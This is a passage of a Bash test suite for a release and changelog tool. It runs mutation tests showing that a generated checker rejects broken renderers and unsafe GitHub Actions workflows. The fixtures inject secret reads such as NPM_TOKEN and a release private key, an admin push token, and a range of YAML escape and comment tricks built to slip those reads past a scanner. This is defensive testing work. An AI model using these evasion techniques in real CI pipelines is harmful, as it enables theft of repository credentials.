schedule_adopter_script "$optional_adr_test_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "changelog-only caller accepts stale optional ADR test payload with current pin"
else
  grep -qF 'is not the test pinned at' "$ADOPTER_LOG" \
    && pass "changelog-only caller verifies optional ADR test payload, not just its pin marker" \
    || fail "stale optional ADR test failed without content-digest diagnosis: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

if caller_case_prepare "$(basename "$adopter")" owner_43; then
  ensure_released_adopter
  { [ -f "$adopter/CHANGELOG/v1.0.0.md" ] && [ -e "$adopter/CHANGELOG.md" ]; } \
    && pass "fixture release really consumed NEXT/ and wrote released history" \
    || fail "fixture release produced no released tree; the next check would be vacuous"

  # The regression. Nothing in the hand-copied shape survived this step.
fi
schedule_adopter_script "$adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite still passes AFTER a real release (#309)"
else
  fail "emitted suite breaks on the first release: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# --------------------------------------------------------------------------
# #399 (duplicate #419): the render guard must tolerate ONLY an emptied NEXT/.
#
# The guard exists because `render-next` exits non-zero once a release has
# consumed NEXT/. Keyed on the exit status alone it reported
# `ok - no unreleased fragments to render` for EVERY renderer failure — an
# unreachable contract fetch, a digest mismatch, a malformed fragment, a missing
# python3, the #398 argv ceiling — and `2>/dev/null` discarded the only sentence
# that said which. A broken adopter announced a clean release.
#
# The two cases below are the same renderer failure distinguished only by whether
# fragments remain, which is why the tree and not the status has to decide.
# --------------------------------------------------------------------------
break_renderer() { # break_renderer <dir>
  # Fail the way a real adopter fails — the renderer exits non-zero with a
  # diagnostic on stderr — rather than by deleting it, which would trip the
  # earlier "is not executable" check and pass for the wrong reason. The
  # gen-changelog-caller.sh marker is kept so the "delegates to the contract"
  # check still passes and this fixture isolates the render guard alone.
  cat >"$1/scripts/render-next.sh" <<BROKEN
#!/usr/bin/env sh
# Generated by verJSON/.github scripts/gen-changelog-caller.sh renderer $sha
# gen-changelog-caller.sh
# The pin line is required: the emitted suite checks the renderer carries the
# same CONTRACT_REF before it ever renders, so a stub without it dies early and
# the render guard is never reached — which is how this fixture first passed for
# the wrong reason.
CONTRACT_REF="$sha"
echo "render-next: could not fetch the pinned contract (simulated)" >&2
exit 7
BROKEN
  chmod +x "$1/scripts/render-next.sh"
}

# A. Fragments present and the renderer broken: this must FAIL. It is the whole
#    defect — before the fix the suite reported success here.
broken="$tmproot/adopter-broken-renderer"
if caller_case_prepare "$(basename "$broken")" owner_44; then
  build_adopter "$broken"
  break_renderer "$broken"
fi
schedule_adopter_script "$broken" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "#399: a broken renderer with fragments still in NEXT/ reported success"
else
  pass "#399: a broken renderer with fragments present fails the suite"
  # The cause must reach the operator. Swallowing stderr is half the defect: a
  # failure that names nothing sends the adopter to the wrong file.
  grep -q 'could not fetch the pinned contract' "$ADOPTER_LOG" \
    && pass "#399: the renderer's own stderr is surfaced, not discarded" \
    || fail "#399: the failure hid the renderer's diagnostic: $(tail -3 "$ADOPTER_LOG")"
  grep -qE 'unreleased fragment\(s\) still in NEXT/' "$ADOPTER_LOG" \
    && pass "#399: the failure says why this is not the post-release case" \
    || fail "#399: the failure does not distinguish itself from an emptied NEXT/"
fi
SCHED_SCRIPT
)"

# B. The tolerated case, still tolerated. Without this, the fix could satisfy A
#    by failing on every non-zero exit — which would break every adopter the
#    moment they released, the exact regression the guard was added to avoid.
released_broken="$tmproot/adopter-released-broken"
if caller_case_prepare "$(basename "$released_broken")" owner_45; then
  build_adopter "$released_broken"
  python3 "$contract_src" release --repo-root "$released_broken" --version v1.0.0 >/dev/null 2>&1
  [ -z "$(find "$released_broken/NEXT" -maxdepth 1 -type f -name '*.md' \
      ! -name 'README.md' ! -name '0000-archive.md' 2>/dev/null)" ] \
    && pass "#399 fixture: the release really emptied NEXT/, so case B is not vacuous" \
    || fail "#399 fixture: NEXT/ still holds fragments; case B would prove nothing"
  break_renderer "$released_broken"
fi
schedule_adopter_script "$released_broken" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "#399: an emptied NEXT/ still tolerates a non-zero renderer exit"
else
  fail "#399: the fix broke the post-release case it exists to allow: $(tail -3 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

inject_render_failure() { # inject_render_failure <dir> <renderer|download|digest|python>
  local renderer="$1/scripts/render-next.sh"
  case "$2" in
    renderer)
      break_renderer "$1"
      ;;
    download)
      python3 - "$renderer" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
needle = 'root="$(cd "$(dirname "$0")/.." && pwd)"\n'
replacement = needle + '''
XDG_CACHE_HOME="$root/.download-failure-cache"
curl() { echo "simulated contract download failure" >&2; return 22; }
'''
if text.count(needle) != 1:
    raise SystemExit("cannot locate generated renderer root")
open(path, "w", encoding="utf-8").write(text.replace(needle, replacement))
PY
      ;;
    digest)
      sed -i \
        -e 's/^CONTRACT_SHA256="[0-9a-f]\{64\}"$/CONTRACT_SHA256="0000000000000000000000000000000000000000000000000000000000000000"/' \
        -e "/^root=/a XDG_CACHE_HOME=\"\$root/.digest-failure-cache\"" \
        "$renderer"
      ;;
    python)
      sed -i 's/^exec python3 /exec verjson-missing-python3 /' "$renderer"
      ;;
    *)
      return 2
      ;;
  esac
}

for failure in renderer download digest python; do
  failing="$tmproot/adopter-$failure-failure"
  if caller_case_prepare "$(basename "$failing")" owner_46; then
    build_adopter "$failing"
    inject_render_failure "$failing" "$failure"
  fi
  schedule_adopter_script "$failing" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'render-next failed for a reason other than an emptied NEXT/' \
  "a $failure failure with renderable NEXT/ fragments fails closed" \
  "a $failure failure with renderable NEXT/ fragments reported success"
SCHED_SCRIPT
)"

  emptied="$tmproot/adopter-$failure-empty"
  if caller_case_prepare "$(basename "$emptied")" owner_47; then
    build_adopter "$emptied"
    python3 "$contract_src" release --repo-root "$emptied" --version v1.0.0 >/dev/null 2>&1
    inject_render_failure "$emptied" "$failure"
  fi
  schedule_adopter_script "$emptied" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "a genuinely emptied NEXT/ remains distinct from a $failure failure"
else
  fail "an emptied NEXT/ is mistaken for a $failure failure: $(tail -3 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
done

# An adopter with nothing to publish has no release.yml; `agents` and
# `github-runner` are in exactly that shape and must not be forced to invent one.
if caller_case_prepare "$(basename "$tmproot/adopter-norelease")" owner_48; then
  build_adopter "$tmproot/adopter-norelease" no
fi
schedule_adopter_script "$tmproot/adopter-norelease" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite tolerates an adopter with no release workflow"
else
  fail "emitted suite requires a release workflow: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# An unreleased NEXT/ has no upper bound: fragments are per-change, never
# batched, and only a release consumes them. Crossing 128 KiB of rendered output
# — MAX_ARG_STRLEN, the per-string execve ceiling, not the far larger ARG_MAX —
# killed the emitted suite with a bare "Argument list too long" and exit 126,
# naming neither the changelog nor the fragment count. Nothing could be released
# past it either, because the release path runs this suite (#398).
oversize="$tmproot/adopter-oversize"
build_adopter "$oversize"
filler="$(head -c 20000 </dev/zero | tr '\0' x)"
for day in 01 02 03 04 05 06 07 08; do
  issue=$((100 + 10#$day))
  cat >"$oversize/NEXT/2026-06-$day-issue-$issue-bulk.md" <<FRAGMENT
---
date: 2026-06-$day
issue: $issue
title: Bulk entry $day
---

$filler
FRAGMENT
done
git -C "$oversize" add -A
git -C "$oversize" commit -qm bulk

# Asserted, not assumed: a fixture that quietly renders under the ceiling would
# leave the case below passing for the wrong reason.
rendered_bytes="$( (cd "$oversize" && ./scripts/render-next.sh) | wc -c )"
[ "$rendered_bytes" -gt 131072 ] \
  && pass "oversize fixture renders past MAX_ARG_STRLEN ($rendered_bytes bytes)" \
  || fail "oversize fixture renders only $rendered_bytes bytes; the next check is vacuous"

# Exit 0 alone is not enough. The render block is guarded, and its else branch
# reports "no unreleased fragments" and exits 0 for *any* renderer failure — so a
# ceiling that migrated into the renderer would leave this case green with the
# render assertions never executed. Require the positive line.
schedule_adopter_script "$oversize" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ] && grep -q 'every unreleased fragment renders with its metadata linkage' "$ADOPTER_LOG"; then
  pass "emitted suite survives a NEXT/ larger than MAX_ARG_STRLEN (#398)"
else
  fail "emitted suite dies on or skips a large unreleased log: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# A suite that passes everywhere is worthless. Each case below breaks exactly one
# invariant in a fresh adopter and requires a non-zero exit.
drain_adopter_jobs
reject_seq=0
# Mode as well as content: one of the mutations below only clears the executable
# bit, and a content-only fingerprint reports that as "changed nothing".
fingerprint() {
  ( cd "$1" && find . -type f -printf '%m %p\n' -exec sha256sum {} + | sort )
}

expect_rejection_body() {
  # expect_rejection_body <seq> <label> <mutator-fn> [mutator-args...]
  local seq="$1" label="$2" mutator="$3" dir
  shift 3
  dir="$tmproot/reject-$seq"
  build_adopter "$dir"
  # A mutation that edits nothing is rejected by nothing, and the case still
  # reads green — which is how a guard that cannot fail survives a review. The
  # fixture is fingerprinted before and after so a silently no-op mutator is a
  # failure of this file, not an endorsement of the emitted suite.
  fingerprint "$dir" >"$tmproot/before-$seq"
  "$mutator" "$dir" "$@"
  fingerprint "$dir" >"$tmproot/after-$seq"
  if cmp -s "$tmproot/before-$seq" "$tmproot/after-$seq"; then
    fail "mutation for '$label' changed nothing; the case is vacuous"
    return
  fi
  ADOPTER_ISOLATED_LOG=1 run_adopter "$dir" \
    && fail "emitted suite accepted $label" \
    || pass "emitted suite rejects $label"
}

expect_rejection() {
  # expect_rejection --reason <text> [--pass <msg>] [--fail <msg>] <label> <mutator-fn> [mutator-args...]
  #
  # A nonzero exit alone proves only that something refused the mutation, so
  # every case names the diagnostic it expects (#1974). The reason is checked
  # inside the case's own job against its own log: the main thread never waits
  # on one case to grep it, so the ADOPTER_SLOTS pool stays full.
  local reason='' pass_msg='' fail_msg='' label mutator seq result log
  while [ "$#" -gt 0 ]; do
    case "$1" in
      --reason) reason="$2"; shift 2 ;;
      --pass) pass_msg="$2"; shift 2 ;;
      --fail) fail_msg="$2"; shift 2 ;;
      *) break ;;
    esac
  done
  label="$1" mutator="$2"
  shift 2
  # Checked before shard selection, so every shard refuses an unasserted case.
  [ -n "$reason" ] || { echo "FAIL - expect_rejection '$label' names no expected reason"; exit 1; }
  pass_msg="${pass_msg:-emitted suite rejects $label for its stated reason}"
  fail_msg="${fail_msg:-emitted suite rejected $label for another reason}"
  if ! caller_case_take "$label"; then
    return 0
  fi
  reject_seq=$((reject_seq + 1))
  seq="$reject_seq"
  result="$tmproot/reject-result-$seq"
  (
    fails=0
    caller_case_nested=1
    ADOPTER_ISOLATED_LOG=1
    expect_rejection_body "$seq" "$label" "$mutator" "$@"
    log="$tmproot/reject-$seq.contract-out"
    if grep -qF -- "$reason" "$log" 2>/dev/null; then
      pass "$pass_msg"
    else
      fail "$fail_msg: $(tail -2 "$log" 2>/dev/null)"
    fi
    printf '%s\n' "$fails" >"$result"
  ) &
  last_rejection_pid="$!"
  last_rejection_log="$tmproot/reject-$seq.contract-out"
  last_rejection_copy=
  last_rejection_origin=
  adopter_job_pids+=("$last_rejection_pid")
  adopter_job_results+=("$result")
  pump_adopter_jobs
}

expect_release_mode_rejection_body() {
  local seq="$1" release_mode="$2" label="$3" mutator="$4" expected="$5" dir
  dir="$tmproot/reject-$seq"
  build_adopter "$dir" yes workflow "$release_mode"
  fingerprint "$dir" >"$tmproot/before-$seq"
  "$mutator" "$dir"
  fingerprint "$dir" >"$tmproot/after-$seq"
  if cmp -s "$tmproot/before-$seq" "$tmproot/after-$seq"; then
    fail "mutation '$label' changed nothing; vacuous"
    return
  fi
  if ADOPTER_ISOLATED_LOG=1 run_adopter "$dir"; then
    fail "emitted suite accepted $label"
  elif grep -qF "$expected" "$dir.contract-out"; then
    pass "emitted suite rejects $label for the expected reason"
  else
    fail "emitted suite rejected $label for another reason: $(tail -2 "$dir.contract-out")"
  fi
}

expect_release_mode_rejection() {
  local release_mode="$1" label="$2" mutator="$3" expected="$4" seq result
  if ! caller_case_take "$label"; then
    return 0
  fi
  reject_seq=$((reject_seq + 1))
  seq="$reject_seq"
  result="$tmproot/reject-result-$seq"
  (
    fails=0
    caller_case_nested=1
    ADOPTER_ISOLATED_LOG=1
    expect_release_mode_rejection_body "$seq" "$release_mode" "$label" "$mutator" "$expected"
    printf '%s\n' "$fails" >"$result"
  ) &
  last_rejection_pid="$!"
  last_rejection_log="$tmproot/reject-$seq.contract-out"
  last_rejection_copy=
  last_rejection_origin=
  adopter_job_pids+=("$last_rejection_pid")
  adopter_job_results+=("$result")
  pump_adopter_jobs
}

break_pin() {
  sed -i 's/^CONTRACT_REF=.*/CONTRACT_REF="deadbeefdeadbeefdeadbeefdeadbeefdeadbeef"/' \
    "$1/scripts/render-next.sh"
}
handwrite_renderer() {
  printf '#!/usr/bin/env bash\nCONTRACT_REF="%s"\necho hand-rolled\n' "$sha" \
    >"$1/scripts/render-next.sh"
}
add_releaserc() { printf '{"branches":["main"]}\n' >"$1/.releaserc.json"; }
add_authored_log() { printf '# NEXT\n\n## An entry\n\nBody.\n' >"$1/NEXT.md"; }
uncanonical_fragment() {
  printf -- '---\ndate: 2026-08-01\nissue: 9\ntitle: Bad name\n---\n\nBody.\n' \
    >"$1/NEXT/2026-08-01-bad-name.md"
}
strip_executable() { chmod -x "$1/scripts/render-next.sh"; }
# The generated caller supplies only the dedicated App identity material. The
# reusable workflow owns token minting and constrains it to this repository.
drop_release_app_client_id() {
  sed -i '/^      release_app_client_id: /d' "$1/.github/workflows/release.yml"
}
drop_release_environment() {
  sed -i '/^      release_environment: /d' "$1/.github/workflows/release.yml"
}
restore_org_admin_token() {
  sed -i '/^      release_environment: /c\      push_token: ${{ secrets.ORG_ADMIN_TOKEN }}' \
    "$1/.github/workflows/release.yml"
}
wire_github_token() {
  sed -i '/^      release_environment: /c\      push_token: ${{ secrets.GITHUB_TOKEN }}' \
    "$1/.github/workflows/release.yml"
}
grant_snapshot_github_token_write() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("  snapshot:")
end = text.index("  publish:", start)
snapshot = text[start:end]
needle = "      contents: read\n"
if needle not in snapshot:
    raise SystemExit("snapshot fixture no longer has a read-only GITHUB_TOKEN")
snapshot = snapshot.replace(needle, "      contents: write\n", 1)
open(path, "w", encoding="utf-8").write(text[:start] + snapshot + text[end:])
PY
}

# A credential guard that pipes a job block into `grep -q` under pipefail fails
# open once the block outgrows the pipe: grep exits on its first match, the
# still-writing producer dies of SIGPIPE, and the negated pipeline reads the
# 141 as "no match". So the reference sits first and a MiB of ordinary YAML
# follows it, far past the 64 KiB default pipe capacity, so the race is
# deterministic.
bury_credential_in_large_job() {
  # bury_credential_in_large_job <adopter> <job-header> <anchor-line> <inserted-line>...
  local workflow="$1/.github/workflows/release.yml"
  shift
  python3 - "$workflow" "$@" <<'PY'
import sys

path, job, anchor, *inserted = sys.argv[1:]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
start = lines.index(job + "\n")
at = lines.index(anchor + "\n", start) + 1
indent = inserted[-1][: len(inserted[-1]) - len(inserted[-1].lstrip())]
padding = [indent + "release_notes_preamble: |\n"]
padding += [indent + "  " + "p" * 4096 + "\n" for _ in range(256)]
lines[at:at] = [line + "\n" for line in inserted] + padding
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
forward_credential_from_large_snapshot() {
  bury_credential_in_large_job "$1" "  snapshot:" "    with:" \
    '      push_token: ${{ github.token }}'
}
leak_secret_into_large_build_job() {
  bury_credential_in_large_job "$1" "  build:" "    timeout-minutes: 45" \
    "    env:" '      LEAKED: ${{ secrets.RELEASE_APP_PRIVATE_KEY }}'
}
# A hand-edited caller changes the value of an input changelog-release.yml
# declares. The snapshot job is pinned byte for byte to the generator's, so
# every such edit is rejected by that pin, whatever the value spells; the
# expression scan behind it is defense in depth, and the build job's scan is
# exercised directly below.
set_snapshot_input() {
  # set_snapshot_input <adopter> <input> [replacement-line]...
  python3 - "$1/.github/workflows/release.yml" "${@:2}" <<'PY'
import sys

path, key, *replacement = sys.argv[1:]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
start = lines.index("  snapshot:\n")
at = next(
    index for index in range(start, len(lines))
    if lines[index].startswith("      %s: " % key)
)
lines[at:at + 1] = [line + "\n" for line in replacement]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
snapshot_input_index_token() {
  set_snapshot_input "$1" component "      component: \${{ github['token'] }}"
}
snapshot_input_token_after_quoted_hash() {
  set_snapshot_input "$1" component '      component: "x # ${{ github.token }}"'
}
snapshot_input_dotted_secret() {
  set_snapshot_input "$1" component '      component: ${{ secrets.NPM_TOKEN }}'
}
snapshot_input_index_secret() {
  set_snapshot_input "$1" component "      component: \${{ secrets['NPM_TOKEN'] }}"
}
snapshot_input_block_scalar_hash_line() {
  set_snapshot_input "$1" component '      component: |' '        # ${{ github.token }}'
}
snapshot_input_hash_after_escaped_quote() {
  set_snapshot_input "$1" component '      component: "\" # ${{ github.token }}"'
}
snapshot_input_multiline_quoted_hash_line() {
  set_snapshot_input "$1" component '      component: "x' '        # ${{ github.token }}"'
}
snapshot_input_object_wildcard() {
  set_snapshot_input "$1" component "      component: \${{ join(github.*, ',') }}"
}
snapshot_input_unverified_version() {
  set_snapshot_input "$1" version '      version: ${{ inputs.version }}'
}
snapshot_input_suffixed_prefix() {
  set_snapshot_input "$1" prefix '      prefix: ${{ inputs.prefix }}-rc'
}
snapshot_input_dropped() {
  set_snapshot_input "$1" fragments
}
# The build job is scanned rather than pinned. A `#`-leading line inside a
# block scalar is script text, not a comment, and an object filter over the
# github context reads every property of it.
build_heredoc_hash_line_token() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index("          mkdir -p release-artifacts\n", lines.index("  build:\n")) + 1
lines[at:at] = [
    "          cat >release-notes.txt <<'NOTES'\n",
    "          # ${{ github.token }}\n",
    "          NOTES\n",
]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
build_env_line() {
  python3 - "$1/.github/workflows/release.yml" "$2" <<'PY'
import sys

path, entry = sys.argv[1:]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index("    timeout-minutes: 45\n", lines.index("  build:\n")) + 1
lines[at:at] = ["    env:\n", entry + "\n"]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
build_env_object_wildcard() {
  build_env_line "$1" "      RELEASE_CONTEXT: \${{ join(github.*, ',') }}"
}
# YAML decodes a double-quoted escape before Actions reads the value, so an
# escape can spell an expression opener and context name no raw-text scan sees.
build_env_escaped_expression() {
  build_env_line "$1" '      RELEASE_CONTEXT: "\x24{{ toJSON(\x67ithub) }}"'
}
build_extra_action_step() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index("          mkdir -p release-artifacts\n", lines.index("  build:\n"))
at = max(index for index in range(lines.index("  build:\n"), at) if lines[index].startswith("      - name: "))
lines[at:at] = [
    "      - name: Prepare the build\n",
    "        uses: example/prepare-build@" + "0" * 40 + "\n",
]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
build_matrix_extra_key() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index("            dependency-index: 0\n", lines.index("  build:\n")) + 1
lines[at:at] = ["            container: 'docker.io/example/builder'\n"]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
snapshot_extra_field() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index("    secrets: inherit\n", lines.index("  snapshot:\n")) + 1
lines[at:at] = ["    concurrency: release-snapshot\n"]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
# A `#` line inside a block scalar is content, not a YAML comment, so the pin
# compares it even though comments beside the generated wiring are allowed.
build_run_body_hash_line() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index("          mkdir -p release-artifacts\n", lines.index("  build:\n")) + 1
lines[at:at] = ["          # The release notes are built separately.\n"]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
# The verify job is pinned step by step rather than whole, so a value it
# accepts is read by the scan, and the scan refuses any scalar YAML would decode
# into something other than its raw text.
verify_metadata_env_line() {
  python3 - "$1/.github/workflows/release.yml" "${@:2}" <<'PY'
import sys

path, *entries = sys.argv[1:]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
start = lines.index("      - name: Prepare release package metadata\n", lines.index("  verify:\n"))
at = lines.index("        env:\n", start) + 1
lines[at:at] = [entry + "\n" for entry in entries]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
verify_escaped_expression() {
  verify_metadata_env_line "$1" '          RELEASE_CONTEXT: "\x24{{ toJSON(\x67ithub) }}"'
}
verify_quoted_scalar_behind_block_header() {
  verify_metadata_env_line "$1" \
    "          RELEASE_LABEL: ${2:-}\"release" \
    '            notes: |' \
    '              \x24{{ toJSON(\x67ithub) }}"'
}
# The emitted suite has no YAML parser, so the scanner refuses node properties
# outright: a tag or anchor in front of a quote hid the quote from the earlier
# scanner, which then took `notes: |` for a block scalar and skipped the escape.
verify_tagged_quoted_scalar_behind_block_header() {
  verify_quoted_scalar_behind_block_header "$1" '!!str '
}
verify_nonspecific_tagged_quoted_scalar_behind_block_header() {
  verify_quoted_scalar_behind_block_header "$1" '! '
}
verify_verbatim_tagged_quoted_scalar_behind_block_header() {
  verify_quoted_scalar_behind_block_header "$1" '!<tag:yaml.org,2002:str> '
}
verify_anchored_quoted_scalar_behind_block_header() {
  verify_quoted_scalar_behind_block_header "$1" '&label '
}
# A doubled quote decodes to one, so the scan's reading of where an expression
# ends differs from the expression Actions evaluates.
verify_escaped_single_quote_expression() {
  verify_metadata_env_line "$1" \
    "          RELEASE_CONTEXT: '\${{ format(''}}'') || toJSON(secrets) }}'"
}
# str.splitlines() breaks at U+2028, which YAML 1.2 reads as text: the scanner
# saw a block scalar header inside a comment, indented so the env entries below
# it read as that scalar's body, and skipped the escape among them.
verify_line_separator_in_comment() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
start = lines.index("      - name: Prepare release package metadata\n", lines.index("  verify:\n"))
at = lines.index("        env:\n", start) + 1
lines[at:at] = [
    "          RELEASE_LABEL: release # note\u2028        notes: |\n",
    '          RELEASE_CONTEXT: "\\x24{{ toJSON(\\x67ithub) }}"\n',
]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
# The generator writes each mode's whole job set. An extra job could select
# the release environment or read any secret beside the pinned ones.
add_release_job() {
  python3 - "$1/.github/workflows/release.yml" "${@:2}" <<'PY'
import sys

path, *job = sys.argv[1:]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index("  publish:\n")
lines[at:at] = [line + "\n" for line in job] + ["\n"]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
add_release_environment_job() {
  add_release_job "$1" '  notes:' '    runs-on: ubuntu-24.04' '    environment: release-app' \
    '    steps:' '      - run: echo notes'
}
add_secret_reading_job() {
  add_release_job "$1" '  notes:' '    runs-on: ubuntu-24.04' '    steps:' \
    '      - run: echo "${{ secrets.NPM_TOKEN }}"'
}
duplicate_snapshot_job() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
start = lines.index("  snapshot:\n")
end = next(i for i in range(start + 1, len(lines)) if lines[i].startswith("  ") and not lines[i].startswith("   ") and lines[i].strip())
lines[end:end] = lines[start:end]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
publish_environment() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index("    timeout-minutes: 15\n", lines.index("  publish:\n")) + 1
lines[at:at] = ["    environment: release-app\n"]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
# A quote inside a comment opened an expression string in the raw-text scan,
# and that string hid the live value on the next line. The scan now reads the
# lines with comments blanked, and every scalar must close what it opens.
verify_comment_carried_expression() {
  verify_metadata_env_line "$1" \
    "          # \${{ '" \
    '          RELEASE_CONTEXT: ${{ secrets.NPM_TOKEN }}' \
    "          # ' }}"
}
verify_trailing_comment_carried_expression() {
  verify_metadata_env_line "$1" \
    "          RELEASE_LABEL: release # \${{ '" \
    '          RELEASE_CONTEXT: ${{ secrets.NPM_TOKEN }}' \
    "          RELEASE_NOTE: none # ' }}"
}
# The same carry without a comment: one value leaves an expression string open
# and a later value closes it, so the scan read the middle value as a string.
verify_value_carried_expression() {
  verify_metadata_env_line "$1" \
    "          RELEASE_LABEL: \${{ 'release" \
    '          RELEASE_CONTEXT: ${{ secrets.NPM_TOKEN }}' \
    "          RELEASE_NOTE: none' }}"
}
# A key and its value are separate scalars, but on one line the scan read an
# expression string opened in the key as running through the value, which
# YAML decodes to a live secrets read. Only the mapping-key refusal sees it:
# the line as a whole closes every expression it opens.
verify_expression_in_mapping_key() {
  verify_metadata_env_line "$1" \
    "          \"RELEASE_NOTE \${{ '\": \"\${{ secrets.NPM_TOKEN }} '}}\""
}
verify_expression_in_flow_collection() {
  verify_metadata_env_line "$1" \
    "          RELEASE_LABELS: [\"\${{ 'a\", \"\${{ secrets.NPM_TOKEN }}\", \"' }}\"]"
}
build_comment_carried_expression() {
  build_env_line "$1" "      # \${{ '"
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index("      # ${{ '\n", lines.index("  build:\n")) + 1
lines[at:at] = ["      RELEASE_CONTEXT: ${{ secrets.NPM_TOKEN }}\n", "      # ' }}\n"]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
# The workflow-scope scan read comment-stripped lines, but that strip treats a
# quote in a plain scalar as opening a string and so keeps the comment after
# it, whose expression string then hid the token read on the next line.
workflow_scope_comment_carried_expression() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
old = "name: Release\nrun-name: Release ${{ inputs.version || 'auto' }} ${{ inputs.selector_digest || 'manual' }}\n"
if text.count(old) != 1:
    raise SystemExit("the release caller lost its name and run-name")
text = text.replace(old, (
    "name: Release it's # ${{ '\n"
    "run-name: Release ${{ inputs.version || 'auto' }} ${{ inputs.selector_digest || 'manual' }} ${{ github.token }}\n"
))
open(path, "w", encoding="utf-8").write(text)
PY
}
snapshot_comment_carried_expression() {
  set_snapshot_input "$1" component \
    "      # \${{ '" '      component: ${{ secrets.NPM_TOKEN }}' "      # ' }}"
}
# A quoted key after a sequence dash left the scanner's block scalar parent at
# the dash, so the step's remaining keys read as the body of that empty scalar
# and an escape among them was never refused. YAML decodes the env value below
# to a live secrets read.
verify_dash_quoted_key_block_header() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index("      - name: Prepare release package metadata\n", lines.index("  verify:\n"))
if not (lines[at + 1].startswith("        if: ") and lines[at + 2] == "        env:\n"):
    raise SystemExit("the metadata step lost its if and env lines")
lines[at:at + 3] = [
    '      - "if": |\n',
    "        name: Prepare release package metadata\n",
    "        env:\n",
    '          RELEASE_CONTEXT: "\\x24{{ secrets.NPM_TOKEN }}"\n',
]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
# A block scalar header alone on its line took that line's column as the
# scalar's parent. YAML indents the body past the key on the line above, so
# the body line below read as structure and its `#` as a comment the scan
# blanked, while YAML decodes it to a live secrets read.
verify_block_header_on_own_line() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
start = lines.index("      - name: Prepare release package metadata\n", lines.index("  verify:\n"))
at = lines.index("        env:\n", start)
lines[at:at] = [
    "        working-directory:\n",
    "          >-\n",
    "          . # ${{ secrets.NPM_TOKEN }}\n",
]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
# The open-expression check took text ending in `}}` for a closed expression,
# but here those braces sit inside the string the scalar leaves open, so the
# scan's string ran on through the secrets read below it.
verify_open_string_ending_in_braces() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
start = lines.index("      - name: Prepare release package metadata\n", lines.index("  verify:\n"))
at = lines.index("        env:\n", start)
lines[at:at + 1] = [
    "        working-directory: >-\n",
    "          ${{ 'a }}\n",
    "        env:\n",
    "          RELEASE_CONTEXT: ${{ secrets.NPM_TOKEN }}\n",
    "          RELEASE_TAIL: x' }}\n",
]
